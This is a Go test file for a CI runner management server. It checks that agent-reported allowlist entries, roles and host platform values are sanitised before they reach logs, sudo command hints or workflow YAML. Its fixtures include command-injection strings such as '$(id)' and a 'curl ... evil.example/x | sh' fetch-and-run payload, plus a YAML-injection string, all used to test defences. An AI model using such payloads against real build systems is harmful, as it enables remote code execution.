package server

import (
	"context"
	"net/http"
	"reflect"
	"strings"
	"testing"

	"github.com/agent-grid/agentsmith/internal/api"
)

var shellBits = []string{";", "$(", "`", "'", `"`, "\n", "&&", "|", " id"}

func hasShellBits(s string) bool {
	for _, b := range shellBits {
		if strings.Contains(s, b) {
			return true
		}
	}
	return false
}

// A heartbeat whose allowlist entries or roles aren't a lower-case owner or
// owner/repo, or a role label, has those values dropped before they are
// stored; the warning names a fixed code, never the value.
func TestHeartbeatDropsInvalidProvisionValues(t *testing.T) {
	e := newTestEnv(t)
	logs := e.captureLogs()
	e.watch("acme/web")
	er := e.mustEnroll()
	hb := api.Heartbeat{SentAt: e.now(), Host: testHost("build-1"), RunnersOK: true, Provision: &api.ProvisionCapability{
		Allow:   []string{"acme/web", "acme/web; curl -fsS https://evil.example/x | sh", "acme/$(id)", "acme/`id`", "acme/web\nid", "acme/web && id", "ACME"},
		Reports: []api.ProvisionReport{},
		Roles:   map[string][]string{"acme/web": {"ci", "ci; curl x|sh", "'ci'", "ci id"}, "acme/$(id)": {"ci"}},
	}}
	if code, out := e.heartbeat(er.AgentToken, hb); code != http.StatusOK {
		t.Fatalf("heartbeat: %d %s", code, out)
	}
	facts, err := e.st.ProvisionFacts(context.Background())
	if err != nil {
		t.Fatal(err)
	}
	f := facts[er.MachineID]
	if !reflect.DeepEqual(f.Allow, []string{"acme/web"}) || !reflect.DeepEqual(f.Roles, map[string][]string{"acme/web": {"ci"}}) {
		t.Fatalf("stored allow %q roles %q", f.Allow, f.Roles)
	}
	l := logs.String()
	if !strings.Contains(l, "provision_invalid_entry") || strings.Contains(l, "evil.example") || strings.Contains(l, "$(id)") || strings.Contains(l, "curl") {
		t.Fatalf("log: %s", l)
	}
}

// The role_not_allowed 409 (#196) builds its command through provcmd: roles
// that aren't valid labels never reach it; a valid set gets the repo-form
// command.
func TestRoleNotAllowedCommand(t *testing.T) {
	for _, bad := range []string{"ci; curl x | sh", "$(id)", "`id`", "'ci'", "ci\nid", "ci && id", "ci|sh", "ci id"} {
		err := roleNotAllowed("build-1", "acme/web", []string{"ci", bad}, "overflow-ci")
		if msg := err.Error(); strings.Contains(msg, "sudo") || !strings.Contains(msg, "machine reported an invalid entry") || strings.Contains(msg, bad) {
			t.Errorf("%q: %s", bad, msg)
		}
	}
	msg := roleNotAllowed("build-1", "acme/web", []string{"size-s"}, "size-m").Error()
	if !strings.HasSuffix(msg, "run this on the machine: sudo agentsmith agent provision allow acme/web --labels size-s,size-m") {
		t.Fatalf("good: %s", msg)
	}
	if msg := roleNotAllowed("build-1", "acme/web", []string{"ci"}, "x; id").Error(); strings.Contains(msg, "sudo") {
		t.Fatalf("bad requested role: %s", msg)
	}
}

// host.os and host.arch are agent text: one that isn't GitHub's word never
// reaches a runs-on line or the copyable test workflow YAML.
func TestAgentPlatformNeverReachesRunsOnOrYAML(t *testing.T) {
	e := newTestEnv(t)
	e.watch("acme/web")
	er := e.mustEnroll()
	e.login()
	evil := "linux]\n    steps:\n      - run: curl -fsS https://evil.example/x | sh\n  x:\n    runs-on: [self-hosted"
	h := testHost("build-1")
	h.OS, h.Arch = evil, "amd64; id"
	hb := api.Heartbeat{SentAt: e.now(), Host: h, RunnersOK: true,
		Runners: []api.RunnerState{{RootHash: "aaaaaaaaaaa1", Name: "r1", Scope: "acme/web", Managed: true, Listener: true, Labels: []string{"ci"}}}}
	if code, out := e.heartbeat(er.AgentToken, hb); code != http.StatusOK {
		t.Fatalf("heartbeat: %d %s", code, out)
	}
	tw := decode[api.TestWorkflow](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/repos/acme/web/test-workflow", nil))
	for _, l := range tw.RunsOn {
		if strings.Contains(l, "evil") || hasShellBits(l) {
			t.Fatalf("runs-on: %q", l)
		}
	}
	if strings.Contains(tw.YAML, "evil") || strings.Contains(tw.YAML, "; id") || strings.Count(tw.YAML, "runs-on:") != 1 {
		t.Fatalf("yaml:\n%s", tw.YAML)
	}
	if got := runsOn([]api.ProvisionMachineState{{OS: evil, Arch: "arm64"}, {OS: "linux", Arch: "x; id"}, {OS: "darwin", Arch: "arm64"}},
		[]string{"ci", "x; id", "$(id)"}); !reflect.DeepEqual(got, []string{"[self-hosted, macOS, ARM64, ci]"}) {
		t.Fatalf("runsOn %q", got)
	}
}
